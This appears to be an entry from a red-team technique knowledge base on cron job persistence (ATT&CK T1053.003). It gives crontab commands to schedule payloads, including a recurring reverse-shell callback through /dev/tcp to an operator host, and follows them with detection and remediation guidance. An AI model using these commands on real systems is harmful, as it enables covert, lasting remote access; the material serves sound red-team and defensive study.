---
id: PERS-CRON
title: "Cron Job Persistence"
category: persistence
attack: ["T1053.003"]
platforms: ["linux", "macos"]
tags: ["cron", "crontab", "scheduled-job", "linux"]
tools: ["cron", "crontab"]
risk: medium
---
# Cron Job Persistence

> **ATT&CK:** T1053.003 · **Category:** Persistence · **Platforms:** linux, macos · **OPSEC risk:** medium

## Overview

Schedules a command via cron so a payload or callback runs at fixed intervals or at boot, giving durable, self-healing execution on Linux/Unix. Operators use it for beaconing or to re-spawn a reverse shell after reboots or process death during an engagement. User crontabs need no root; system-wide drop-ins in /etc/cron.d or /etc/cron.* require privileged write access.

## Commands

```bash
# Append a job to the current user's crontab non-interactively (runs every 5 minutes).
(crontab -l 2>/dev/null; echo '*/5 * * * * <COMMAND>') | crontab -
# System-wide drop-in (requires root); note the extra user field cron.d/crontab files use.
echo '* * * * * root <COMMAND>' > /etc/cron.d/<NAME>
# Scheduled reverse-shell callback to the operator listener (appended, so existing jobs are preserved).
(crontab -l 2>/dev/null; echo '*/5 * * * * /bin/bash -c "bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1"') | crontab -
# Append an @reboot job so the payload runs at every boot (piping only the one line to 'crontab -' would overwrite the whole crontab).
(crontab -l 2>/dev/null; echo '@reboot <COMMAND>') | crontab -
# Enumerate/verify another user's crontab (as root).
crontab -l -u <USER>
```

## Detection & OPSEC

cron execution is logged to /var/log/cron (RHEL) or /var/log/syslog (Debian) with CRON[pid] ... (user) CMD (<command>) lines, so the command line is recorded on every run. New or modified entries in /var/spool/cron/crontabs/<user>, /etc/crontab, /etc/cron.d/, and /etc/cron.{hourly,daily,weekly,monthly} are easy FIM/auditd/osquery targets. EDR sees crond as the parent of a shell and, for reverse shells, an outbound /dev/tcp connection on a regular cadence — the fixed interval itself is a beaconing tell. High-frequency jobs (every minute) and interpreter-spawning jobs are noisy; crontab -e edits and execve of crontab are auditable.

## Remediation

Restrict who may use cron with /etc/cron.allow (allowlist) and remove cron.deny ambiguity; least-privilege services so nothing needs root cron. Apply FIM/auditd watch rules on /var/spool/cron and all /etc/cron* paths and alert on changes. Enable and centralize cron logging; baseline legitimate jobs and alert on cron processes spawning shells/interpreters or making network connections, and on reverse-shell patterns like /dev/tcp. Add egress filtering to block unexpected outbound beacons, and use application allowlisting to prevent unauthorized binaries from executing.

## References

- https://attack.mitre.org/techniques/T1053/003/
- https://man7.org/linux/man-pages/man5/crontab.5.html
- https://book.hacktricks.xyz/linux-hardening/privilege-escalation

